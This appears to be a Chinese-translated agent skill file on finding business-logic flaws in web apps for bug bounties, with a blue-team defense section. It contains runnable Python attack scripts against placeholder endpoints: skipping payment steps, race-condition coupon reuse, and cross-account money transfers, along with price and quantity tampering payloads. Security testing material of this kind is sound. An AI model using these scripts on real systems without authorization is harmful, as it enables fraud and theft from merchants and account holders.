---
name: business-logic-bypass
title: 业务逻辑缺陷与绕过
description: 识别并利用 Web 应用核心业务规则与逻辑中的缺陷。本技能侧重于操纵应用工作流程、定价、库存限制与多步骤流程。在狩猎或测试电商、银行或 SaaS 平台时使用本技能——这些场景中不存在标准技术漏洞（如 XSS/SQLi），但应用的逻辑存在缺陷。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [business-logic, bug-bounty, e-commerce, race-conditions, parameter-tampering, order-manipulation]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/logic-flaws/business-logic-bypass/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 业务逻辑缺陷与绕过

## 使用场景
- 在测试关键业务功能时（结账购物车、资金转账、密码重置、订阅层级）。
- 在深度手动渗透测试与漏洞赏金项目中（逻辑漏洞能带来极高的赏金，且无法被自动化扫描器发现）。
- 当标准输入校验工具（SQLmap、XSS Payload）毫无结果时。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已安装 Burp Suite Professional（或 Community）并配置浏览器代理
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：应用测绘与规则识别

```text
# 1. 绘制“正常路径”
# 完全按照预期方式使用应用。购买商品、应用优惠券、结账、追踪物流。
# 使用 Burp Suite 拦截所有流量，并将其发送到 Proxy History。

# 2. 识别业务规则（那些假设）
# 应用假设你会做什么？
# 示例：
# - 用户会使用一次优惠券。
# - 用户不会在购物车中放入负数量。
# - 用户必须在跳到第 4 步（下载）之前完成第 3 步支付。
# - 用户只会从自己拥有的账户转账。
```

### 阶段 2：价格与参数篡改

```python
# 重点：在传输过程中篡改不可见参数或数据类型。

# 1. 负值与整数溢出
# 发送 POST /cart/add
# {"item_id": 12, "quantity": -10}
# 尝试负数量以降低购物车总价。
# 尝试 MAX_INT（2147483647 + 1）使价格回绕为负值。

# 2. 直接操纵价格
# 发送 POST /checkout
# 是由客户端而不是数据库决定价格吗？
# {"item_id": 12, "price": 0.01}

# 3. 货币 / 类型不匹配
# 发送 POST /transfer
# {"amount": "100.00USD", "to": "attacker"}
# 如果更换货币会怎样？{"amount": "100.00JPY"}
# 如果传递数组而不是字符串会怎样？{"amount": [1000]}
```

### 阶段 3：工作流程顺序规避（跳过步骤）

```python
import requests

# 场景：在结账流程中跳过支付步骤
# 步骤 1：/cart → 步骤 2：/shipping → 步骤 3：/payment → 步骤 4：/download
# 攻击：跳过步骤 2+3，直接进入步骤 4

SESSION = requests.Session()
BASE = "https://target.com"

# 步骤 1：将商品加入购物车（合法操作）
SESSION.post(f"{BASE}/api/cart/add", json={"item_id": 42, "quantity": 1})

# 完全跳过步骤 2（配送）与步骤 3（支付）
# 直接跳转到下载端点
resp = SESSION.post(f"{BASE}/api/download_digital_goods", json={"cart_id": "current"})
if resp.status_code == 200:
    print(f"[+] WORKFLOW BYPASS: Downloaded without payment! Response: {resp.text[:200]}")
else:
    print(f"[-] Blocked: {resp.status_code} — Server enforces step ordering")
```

### 阶段 4：优惠券与折扣滥用（竞态条件）

```python
import requests
import concurrent.futures

# 竞态条件：同时多次应用一次性优惠券
BASE = "https://target.com"
COUPON_CODE = "SAVE50"
AUTH_TOKEN = "Bearer YOUR_TOKEN"

def apply_coupon(attempt_num):
    resp = requests.post(
        f"{BASE}/api/cart/apply-coupon",
        json={"coupon": COUPON_CODE},
        headers={"Authorization": AUTH_TOKEN},
        timeout=5,
    )
    return f"Attempt {attempt_num}: {resp.status_code} — {resp.text[:100]}"

# 发起 30 个并发请求以利用 TOCTOU 窗口
with concurrent.futures.ThreadPoolExecutor(max_workers=30) as executor:
    futures = [executor.submit(apply_coupon, i) for i in range(30)]
    for future in concurrent.futures.as_completed(futures):
        result = future.result()
        if "applied" in result.lower() or "200" in result:
            print(f"[+] {result}")
        else:
            print(f"[-] {result}")
```

### 阶段 5：账户 / 信任边界操纵

```python
import requests

BASE = "https://target.com/api/v1"

# 跨对象引用：使用攻击者的认证但引用受害者的资源 ID
ATTACKER_TOKEN = "Bearer ATTACKER_JWT"
VICTIM_ACCOUNT_ID = "ACC-7890"
ATTACKER_ACCOUNT_ID = "ACC-1234"

# 测试 1：使用攻击者的会话从受害者账户转账
resp = requests.post(
    f"{BASE}/transfer",
    json={"from_account": VICTIM_ACCOUNT_ID, "to_account": ATTACKER_ACCOUNT_ID, "amount": 100.00},
    headers={"Authorization": ATTACKER_TOKEN},
)
print(f"Transfer test: {resp.status_code} — {resp.text[:200]}")
if resp.status_code == 200:
    print("[+] CRITICAL: Server does not verify account ownership on transfers!")

# 测试 2：使用免费账户令牌访问高级功能
resp = requests.get(
    f"{BASE}/premium/dashboard",
    headers={"Authorization": ATTACKER_TOKEN},  # 免费账户令牌
    params={"user_ref": VICTIM_ACCOUNT_ID},      # 高级账户引用
)
if resp.status_code == 200 and "premium" in resp.text.lower():
    print("[+] TRUST BOUNDARY BYPASS: Free account accessed premium features!")
```


## 🔵 蓝队检测与防御
- **服务器端事实源**：绝不要信任客户端来决定价格、数量、支付状态或访问级别。完全基于商品 ID 在后端计算价格。
- **工作流程状态机**：确保多步骤流程依赖严格严格的服务器端状态机。除非数据库确认步骤 C 已成功完成，否则步骤 D 不得执行。
- **数据库锁（互斥锁）**：在优惠券应用或资金转账等关键事务中，利用行级数据库锁（例如 `SELECT ... FOR UPDATE`）来防止竞态条件（检查时到使用时缺陷）。
- **类型转换与校验**：对输入进行严格的类型转换。校验数量为大于零的整数。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 业务逻辑 | 支配特定应用如何运作的自定义规则，独立于标准技术代码 |
| 参数篡改 | 在传输过程中修改隐藏表单字段、Cookie 或 API 数据字符串 |
| TOCTOU | 检查时到使用时（Time-of-Check to Time-of-Use）；一种竞态条件，数据在检查权限与执行操作之间被修改 |
| 状态校验 | 在允许后续操作之前确认用户已完成前置条件 |

## 输出格式
```
漏洞赏金提交报告
============================
漏洞：严重业务逻辑缺陷（通过整数溢出操纵价格）
目标：https://shop.target.com/api/cart

摘要：
购物车 API 存在涉及整数溢出的严重逻辑缺陷。通过向购物车添加数量超过 32 位有符号整数容量（例如 2,147,483,648）的商品，计算出的总价会回绕为巨大的负值。

复现步骤：
1. 将任何昂贵商品（例如价值 1,000 美元的笔记本电脑）加入购物车。
2. 拦截请求。修改数量参数：`{"itemId": "123", "quantity": 2147483648}`。
3. 观察购物车总价显示为 `- $2,147,483.00`。
4. 再添加一件昂贵商品，使总价略高于 0 美元，以满足支付网关校验。
5. 成功结账，以 1.00 美元获得价值数千美元的设备。

影响：商店收入模型被完全攻破，可能造成巨大的财务损失。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[Business Logic Vulnerabilities](https://portswigger.net/web-security/logic-flaws)
- OWASP：[Testing for Business Logic](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/README)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/logic-flaws/business-logic-bypass/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
